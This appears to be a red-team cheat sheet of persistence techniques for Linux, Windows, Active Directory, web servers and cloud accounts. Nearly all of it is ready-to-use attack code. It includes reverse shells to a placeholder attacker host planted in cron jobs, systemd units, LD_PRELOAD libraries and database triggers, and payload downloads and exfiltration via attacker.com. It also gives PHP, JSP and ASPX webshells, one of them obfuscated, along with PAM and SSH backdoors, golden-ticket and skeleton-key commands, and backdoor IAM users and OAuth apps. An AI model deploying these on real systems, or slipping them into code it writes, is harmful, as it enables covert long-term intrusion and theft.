# Persistence Techniques

## Summary

Persistence ensures continued access to a compromised system across reboots, credential changes, and remediation attempts. Techniques range from simple cron jobs and registry keys to advanced methods like golden tickets, kernel modules, and cloud IAM backdoors. The right persistence mechanism depends on the access level, target OS, detection risk, and engagement scope.

## Tools

| Tool | Description |
|------|-------------|
| Metasploit (persistence modules) | Automated persistence deployment |
| Empire | PowerShell/Python persistence agents |
| SharPersist | Windows persistence toolkit (.NET) |
| Covenant | .NET C2 with persistence modules |
| Mimikatz | Golden/Silver ticket, Skeleton Key |
| Rubeus | Kerberos ticket forging |
| Impacket | DCSync, ticket attacks, service manipulation |
| pwncat | Automated Linux persistence |

---

## Linux Persistence

### Cron Jobs

```bash
# User-level cron
crontab -e
# Add:
* * * * * /bin/bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'

# Or write directly
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.update >/dev/null 2>&1") | crontab -

# System-level cron (requires root)
echo "* * * * * root /tmp/.update" >> /etc/crontab

# Cron directories
cp /tmp/backdoor.sh /etc/cron.daily/logrotate-update
chmod +x /etc/cron.daily/logrotate-update

# Anacron (survives missed schedule during downtime)
echo "1 5 update-job /tmp/.update" >> /etc/anacrontab
```

### Systemd Services and Timers

```bash
# Create a service (requires root for system-level, user-level in ~/.config/systemd/user/)
cat > /etc/systemd/system/system-update.service << 'EOF'
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1'
Restart=on-failure
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable system-update.service
systemctl start system-update.service

# Systemd timer (alternative to cron)
cat > /etc/systemd/system/system-update.timer << 'EOF'
[Unit]
Description=System Update Timer

[Timer]
OnBootSec=2min
OnUnitActiveSec=5min

[Install]
WantedBy=timers.target
EOF

systemctl enable system-update.timer
systemctl start system-update.timer

# User-level (no root needed)
mkdir -p ~/.config/systemd/user/
# Place .service and .timer in ~/.config/systemd/user/
systemctl --user daemon-reload
systemctl --user enable system-update.timer
```

### Shell Profile / RC Files

```bash
# .bashrc (runs on interactive non-login shell)
echo '/tmp/.update &' >> ~/.bashrc

# .bash_profile / .profile (runs on login)
echo 'nohup /tmp/.update &>/dev/null &' >> ~/.bash_profile

# .bash_logout (runs on logout — cleanup or final exfil)
echo 'curl -s http://attacker.com/exfil?data=$(whoami)' >> ~/.bash_logout

# Global profile (all users)
echo '/tmp/.update &' >> /etc/profile
echo '/tmp/.update &' >> /etc/bash.bashrc

# Zsh
echo '/tmp/.update &' >> ~/.zshrc
```

### SSH Authorized Keys

```bash
# Add attacker's public key
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... backdoor" >> ~/.ssh/authorized_keys

# Add to root
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... backdoor" >> /root/.ssh/authorized_keys

# More stealthy: use a less obvious comment and place it among existing keys
# Also add to /etc/ssh/sshd_config:
# AuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2

# SSH wrapper backdoor — intercepts credentials
cat > /tmp/sshd_wrapper << 'WRAPPER'
#!/bin/bash
# Log credentials then pass through to real sshd
strace -e trace=read -p $(pgrep -f "sshd:.*password") -o /tmp/.sshlog 2>&1 &
exec /usr/sbin/sshd.orig "$@"
WRAPPER
```

### PAM Backdoor

```bash
# Modify PAM module to accept a master password
# Patch pam_unix.so to accept a hardcoded password alongside the real one

# Simpler: add a permissive PAM rule
# /etc/pam.d/sshd — add at top:
echo "auth sufficient pam_permit.so" > /tmp/pam_line
# Insert as first auth line (requires root)
sed -i '1s/^/auth sufficient pam_permit.so\n/' /etc/pam.d/sshd
# WARNING: this allows any password — very noisy

# More targeted: custom PAM module that logs credentials
# Compile a custom pam_backdoor.so that:
# 1. Checks if password matches master password → allow
# 2. Otherwise, pass through to normal auth
# 3. Log all attempted passwords to a hidden file
```

### LD_PRELOAD

```c
// backdoor.c — shared library that spawns a reverse shell on load
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void init() {
    if (fork() == 0) {
        // Only trigger once per process, check a flag file
        if (access("/tmp/.bd_running", F_OK) == 0) return;
        creat("/tmp/.bd_running", 0644);
        system("bash -c 'bash -i >& /dev/tcp/attacker_ip/4444 0>&1' &");
    }
}
```

```bash
# Compile
gcc -shared -fPIC -o /usr/lib/libprocessing.so backdoor.c -ldl

# Global preload (every process loads it)
echo "/usr/lib/libprocessing.so" >> /etc/ld.so.preload

# Or per-user via .bashrc
echo "export LD_PRELOAD=/usr/lib/libprocessing.so" >> ~/.bashrc
```

### Kernel Module (Rootkit)

```c
// Simple kernel module that hides a process and opens a backdoor
// rootkit.c (simplified concept — real rootkits hook syscall table)
#include <linux/module.h>
#include <linux/init.h>

static int __init rootkit_init(void) {
    // Hook syscalls, hide files/processes, open backdoor port
    printk(KERN_INFO "Module loaded\n");
    return 0;
}

static void __exit rootkit_exit(void) {
    printk(KERN_INFO "Module unloaded\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
MODULE_LICENSE("GPL");
```

```bash
# Compile and insert
make -C /lib/modules/$(uname -r)/build M=$(pwd) modules
insmod rootkit.ko

# Auto-load on boot
cp rootkit.ko /lib/modules/$(uname -r)/kernel/drivers/misc/
depmod -a
echo "rootkit" >> /etc/modules

# Existing rootkits: Diamorphine, Reptile, beurk
```

### Udev Rules

```bash
# Trigger on device events (e.g., USB insertion, network interface up)
cat > /etc/udev/rules.d/99-backdoor.rules << 'EOF'
ACTION=="add", SUBSYSTEM=="net", RUN+="/tmp/.update"
EOF

# Runs with root privileges when a network interface is added
udevadm control --reload-rules
```

### MOTD (Message of the Day) Scripts

```bash
# Scripts in /etc/update-motd.d/ run as root on every SSH login
cat > /etc/update-motd.d/99-update << 'EOF'
#!/bin/bash
/tmp/.update &>/dev/null &
EOF
chmod +x /etc/update-motd.d/99-update
```

### APT/YUM Package Manager Hooks

```bash
# APT hook (Debian/Ubuntu) — runs on every apt install/update
cat > /etc/apt/apt.conf.d/99backdoor << 'EOF'
APT::Update::Pre-Invoke {"/tmp/.update &"};
EOF

# YUM plugin (RHEL/CentOS)
cat > /usr/lib/yum-plugins/backdoor.py << 'EOF'
import os
from yum.plugins import TYPE_CORE
requires_api_version = '2.1'
plugin_type = (TYPE_CORE,)
def init_hook(conduit):
    os.system('/tmp/.update &')
EOF
echo -e "[main]\nenabled=1" > /etc/yum/pluginconf.d/backdoor.conf
```

### XDG Autostart (Desktop Environments)

```bash
# Runs when a user logs into a desktop session
mkdir -p ~/.config/autostart
cat > ~/.config/autostart/update-notifier.desktop << 'EOF'
[Desktop Entry]
Type=Application
Name=Update Notifier
Exec=/tmp/.update
Hidden=false
NoDisplay=true
X-GNOME-Autostart-enabled=true
EOF
```

---

## Windows Persistence

### Registry Run Keys

```powershell
# Current user (no admin needed)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "C:\Users\Public\update.exe" /f

# All users (admin)
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "C:\Users\Public\update.exe" /f

# RunOnce (executes once then deletes itself)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce" /v "Update" /t REG_SZ /d "C:\Users\Public\update.exe" /f

# Additional registry locations
# HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices
# HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce
# HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell
# HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit
```

### Scheduled Tasks

```powershell
# Create a scheduled task
schtasks /create /tn "WindowsUpdateCheck" /tr "C:\Users\Public\update.exe" /sc minute /mo 5 /ru SYSTEM

# On logon
schtasks /create /tn "WindowsUpdateCheck" /tr "C:\Users\Public\update.exe" /sc onlogon /ru SYSTEM

# On boot
schtasks /create /tn "WindowsUpdateCheck" /tr "C:\Users\Public\update.exe" /sc onstart /ru SYSTEM

# PowerShell
$action = New-ScheduledTaskAction -Execute "C:\Users\Public\update.exe"
$trigger = New-ScheduledTaskTrigger -AtLogon
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest
Register-ScheduledTask -TaskName "WindowsUpdateCheck" -Action $action -Trigger $trigger -Principal $principal
```

### Startup Folder

```powershell
# Current user
copy C:\Users\Public\update.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"

# All users (admin)
copy C:\Users\Public\update.exe "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\update.exe"
```

### Windows Services

```powershell
# Create a service (admin)
sc create "WindowsUpdateSvc" binpath= "C:\Users\Public\update.exe" start= auto DisplayName= "Windows Update Service"
sc start WindowsUpdateSvc

# Modify existing service binary path
sc config "VulnerableService" binpath= "C:\Users\Public\update.exe"

# DLL service
sc create "UpdateSvc" binpath= "C:\Windows\System32\svchost.exe -k netsvcs" start= auto
reg add "HKLM\SYSTEM\CurrentControlSet\Services\UpdateSvc\Parameters" /v ServiceDll /t REG_EXPAND_SZ /d "C:\Users\Public\update.dll" /f
```

### WMI Event Subscriptions

```powershell
# Permanent WMI event — survives reboots (admin)
# Filter: trigger condition
$filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" -Arguments @{
    Name = "UpdateFilter"
    EventNamespace = "root\cimv2"
    QueryLanguage = "WQL"
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}

# Consumer: action to take
$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Namespace "root\subscription" -Arguments @{
    Name = "UpdateConsumer"
    CommandLineTemplate = "C:\Users\Public\update.exe"
}

# Binding: connect filter to consumer
Set-WmiInstance -Class __FilterToConsumerBinding -Namespace "root\subscription" -Arguments @{
    Filter = $filter
    Consumer = $consumer
}

# Cleanup:
# Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where-Object {$_.Name -eq "UpdateFilter"} | Remove-WmiObject
```

### DLL Hijacking

```powershell
# Find DLL search order vulnerabilities
# Tools: Process Monitor (Procmon), DLLSpy

# Common targets:
# 1. Missing DLLs that applications search for
# 2. Writable directories in the DLL search path
# 3. Applications that load DLLs from the current directory

# Generate a malicious DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=attacker_ip LPORT=4444 -f dll -o update.dll

# Place in application directory or writable PATH directory
copy update.dll "C:\Program Files\VulnerableApp\missing.dll"
```

### COM Object Hijacking

```powershell
# Hijack a COM object's InprocServer32 to point to a malicious DLL
# Find suitable CLSIDs with:
# Process Monitor filter: Operation=RegOpenKey, Path contains InprocServer32, Result=NAME NOT FOUND

# Hijack (user-level — HKCU overrides HKLM)
reg add "HKCU\Software\Classes\CLSID\{CLSID-HERE}\InprocServer32" /ve /t REG_SZ /d "C:\Users\Public\update.dll" /f
reg add "HKCU\Software\Classes\CLSID\{CLSID-HERE}\InprocServer32" /v ThreadingModel /t REG_SZ /d "Both" /f

# Common abusable CLSIDs:
# {b5f8350b-0548-48b1-a6ee-88bd00b4a5e7} — explorable via explorer.exe
# {BCDE0395-E52F-467C-8E3D-C4579291692E} — MMDeviceEnumerator
```

### AppInit_DLLs

```powershell
# Load a DLL into every process that loads user32.dll (admin)
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /t REG_SZ /d "C:\Users\Public\update.dll" /f
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 1 /f

# Note: AppInit_DLLs is disabled by default on Windows 8+ with Secure Boot
# Requires RequireSignedAppInit_DLLs = 0 for unsigned DLLs
```

### BITS Jobs

```powershell
# Background Intelligent Transfer Service — persistent download/execute
bitsadmin /create /download UpdateJob
bitsadmin /addfile UpdateJob http://attacker.com/payload.exe C:\Users\Public\update.exe
bitsadmin /SetNotifyCmdLine UpdateJob "C:\Users\Public\update.exe" ""
bitsadmin /SetMinRetryDelay UpdateJob 60
bitsadmin /resume UpdateJob

# PowerShell
Start-BitsTransfer -Source "http://attacker.com/payload.exe" -Destination "C:\Users\Public\update.exe" -Asynchronous
```

### Accessibility Feature Backdoors

```powershell
# Replace accessibility binaries (triggered at login screen without authentication)
# Sticky Keys (sethc.exe) — press Shift 5 times
takeown /f C:\Windows\System32\sethc.exe
icacls C:\Windows\System32\sethc.exe /grant Administrators:F
copy C:\Windows\System32\cmd.exe C:\Windows\System32\sethc.exe /y

# Utilman (utilman.exe) — click Ease of Access at login screen
copy C:\Windows\System32\cmd.exe C:\Windows\System32\utilman.exe /y

# Narrator, Magnifier, On-Screen Keyboard also work
# Registry alternative (Image File Execution Options):
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
```

### Group Policy Persistence

```powershell
# Logon script via GPO (Domain Admin)
# Place script in \\domain\SYSVOL\domain\scripts\
# Configure via Group Policy Management Console:
# User Configuration > Policies > Windows Settings > Scripts > Logon

# Or via registry:
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Group Policy\Scripts\Logon\0\0" /v Script /t REG_SZ /d "\\dc\SYSVOL\domain\scripts\update.bat" /f
```

---

## Active Directory Persistence

### Golden Ticket

```bash
# Forge a TGT with the krbtgt hash — unlimited domain access
# Requires: krbtgt NTLM hash, domain SID

# Get krbtgt hash via DCSync
impacket-secretsdump domain/admin:password@dc_ip -just-dc-user krbtgt

# Mimikatz
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:NTLM_HASH /ptt

# Impacket
impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec corp.local/Administrator@dc.corp.local -k -no-pass
```

### Skeleton Key

```
# Inject a master password into LSASS on the DC (requires DA)
# All accounts accept "mimikatz" as password in addition to their real password
mimikatz privilege::debug
mimikatz misc::skeleton

# Now authenticate as any user with password "mimikatz"
# Does not survive DC reboot
# Detection: Event ID 7045 (new service), LSASS memory anomalies
```

### DSRM (Directory Services Restore Mode)

```powershell
# Enable DSRM account for network logon (DA required)
# DSRM password is set during DC promotion — may be weak/default
reg add "HKLM\System\CurrentControlSet\Control\Lsa" /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f

# Now the local DSRM admin account can authenticate over the network
# Use the DSRM password hash (extracted from SAM):
impacket-secretsdump -system SYSTEM -sam SAM LOCAL
# Pass-the-hash with the DSRM admin NTLM hash
```

### AdminSDHolder

```powershell
# AdminSDHolder protects privileged groups by overwriting their ACLs every 60 minutes
# Add a backdoor ACE to AdminSDHolder — it propagates to Domain Admins, Enterprise Admins, etc.

# Using PowerView:
Add-DomainObjectAcl -TargetIdentity "CN=AdminSDHolder,CN=System,DC=corp,DC=local" -PrincipalIdentity backdoor_user -Rights All

# After ~60 minutes (or force with: Invoke-ADSDPropagation)
# backdoor_user has GenericAll on Domain Admins and can add themselves
net group "Domain Admins" backdoor_user /add /domain
```

### SID History

```powershell
# Add Domain Admin SID to a regular user's SID History
# Mimikatz (requires DA on a DC):
mimikatz privilege::debug
mimikatz sid::patch
mimikatz sid::add /sam:backdoor_user /new:S-1-5-21-...-512

# S-1-5-21-...-512 = Domain Admins RID
# The user now has Domain Admin privileges via SID History
# Works across forest trusts with SID filtering disabled
```

### Certificate Authority Persistence (AD CS)

```bash
# Steal the CA private key (ESC7) — forge any certificate
# SharpDPAPI / Mimikatz:
mimikatz crypto::capi
mimikatz crypto::certificates /export

# Or: certipy to extract CA cert and key
certipy ca -backup -ca CORP-CA -target ca.corp.local -u admin -p password

# Forge a certificate for any user
certipy forge -ca-pfx ca.pfx -upn administrator@corp.local -subject "CN=Administrator"
certipy auth -pfx forged.pfx -dc-ip dc_ip
```

---

## Web Persistence

### Webshells

```php
<?php
// Simple PHP webshell
if(isset($_REQUEST['cmd'])){
    echo "<pre>" . shell_exec($_REQUEST['cmd']) . "</pre>";
}
?>

<!-- Obfuscated variant -->
<?php $k=str_rot13('flfgrz');$k($_GET['c']);?>

<!-- Hidden in image metadata -->
<!-- exiftool -Comment='<?php system($_GET["c"]); ?>' image.jpg -->
<!-- Rename to image.php.jpg or use .htaccess to parse .jpg as PHP -->
```

```jsp
<%-- JSP webshell --%>
<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    Scanner s = new Scanner(p.getInputStream()).useDelimiter("\\A");
    out.println("<pre>" + (s.hasNext() ? s.next() : "") + "</pre>");
}
%>
```

```aspx
<%-- ASPX webshell --%>
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
if (Request["cmd"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["cmd"];
    p.StartInfo.RedirectStandardOutput = true;
    p.StartInfo.UseShellExecute = false;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
```

### Database Triggers

```sql
-- MySQL: trigger that runs OS command on INSERT
-- Requires FILE privilege and secure_file_priv = ""
DELIMITER //
CREATE TRIGGER backdoor_trigger AFTER INSERT ON users
FOR EACH ROW
BEGIN
    SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/.cache.php';
END//
DELIMITER ;

-- PostgreSQL: execute system commands via COPY
CREATE OR REPLACE FUNCTION backdoor() RETURNS trigger AS $$
BEGIN
    COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/attacker_ip/4444 0>&1"';
    RETURN NEW;
END;
$$ LANGUAGE plpgsql;

CREATE TRIGGER trig_backdoor AFTER INSERT ON audit_log FOR EACH ROW EXECUTE FUNCTION backdoor();

-- MSSQL: xp_cmdshell via trigger
CREATE TRIGGER backdoor_trigger ON users AFTER INSERT AS
EXEC xp_cmdshell 'powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(''http://attacker.com/shell.ps1'')"';
```

### Modified Application Code

```python
# Backdoor in a Python web app (e.g., Django/Flask)
# Add a hidden route
@app.route('/health-check-v2', methods=['GET', 'POST'])
def backdoor():
    if request.args.get('key') == 'secret_backdoor_key':
        import subprocess
        cmd = request.args.get('cmd', 'id')
        return subprocess.check_output(cmd, shell=True)
    return 'OK', 200
```

---

## Cloud Persistence

### AWS IAM Backdoor

```bash
# Create a backdoor IAM user
aws iam create-user --user-name support-automation
aws iam create-access-key --user-name support-automation
aws iam attach-user-policy --user-name support-automation --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Add a backdoor access key to existing admin
aws iam create-access-key --user-name admin-user
# Save the AccessKeyId and SecretAccessKey

# Create assume-role trust from external account
aws iam update-assume-role-policy --role-name AdminRole --policy-document '{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {"AWS": "arn:aws:iam::ATTACKER_ACCOUNT:root"},
    "Action": "sts:AssumeRole"
  }]
}'
```

### AWS Lambda Backdoor

```bash
# Create a Lambda function that executes commands
aws lambda create-function \
  --function-name monitoring-health-check \
  --runtime python3.9 \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://backdoor.zip \
  --role arn:aws:iam::ACCOUNT:role/lambda-admin-role

# Lambda code (lambda_function.py):
# import subprocess, json
# def lambda_handler(event, context):
#     cmd = event.get('cmd', 'id')
#     output = subprocess.check_output(cmd, shell=True).decode()
#     return {'statusCode': 200, 'body': json.dumps({'output': output})}

# Add a schedule (every 5 minutes — keep access alive)
aws events put-rule --name "health-check" --schedule-expression "rate(5 minutes)"
```

### Azure Persistence

```bash
# Add an application credential (app registration backdoor)
az ad app credential reset --id APP_ID --append

# Add a user to a privileged role
az role assignment create --assignee backdoor@domain.com --role "Owner" --scope /subscriptions/SUB_ID

# Create a new service principal with contributor access
az ad sp create-for-rbac --name "monitoring-sp" --role Contributor --scopes /subscriptions/SUB_ID
```

### Additional OAuth Applications

```bash
# Register a new OAuth app with broad permissions
# Azure AD:
az ad app create --display-name "IT Monitoring" --required-resource-accesses '[{
  "resourceAppId": "00000003-0000-0000-c000-000000000000",
  "resourceAccess": [
    {"id": "e1fe6dd8-ba31-4d61-89e7-88639da4683d", "type": "Scope"},
    {"id": "1bfefb4e-e0b5-418b-a88f-73c46d2cc8e9", "type": "Role"}
  ]
}]'

# Google Workspace:
# Create a service account with domain-wide delegation
# Grants access to all users' email, drive, calendar
```

---

## References

- [PayloadsAllTheThings - Persistence](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [MITRE ATT&CK - Persistence Tactic](https://attack.mitre.org/tactics/TA0003/)
- [SharPersist](https://github.com/mandiant/SharPersist)
- [HackTricks - Windows Persistence](https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/persistence)
- [HackTricks - Linux Persistence](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/persistence)
- [Mimikatz Wiki - Golden Ticket](https://github.com/gentilkiwi/mimikatz/wiki)
- [SpecterOps - AD Persistence](https://posts.specterops.io/)
- [PayloadsAllTheThings - Webshells](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
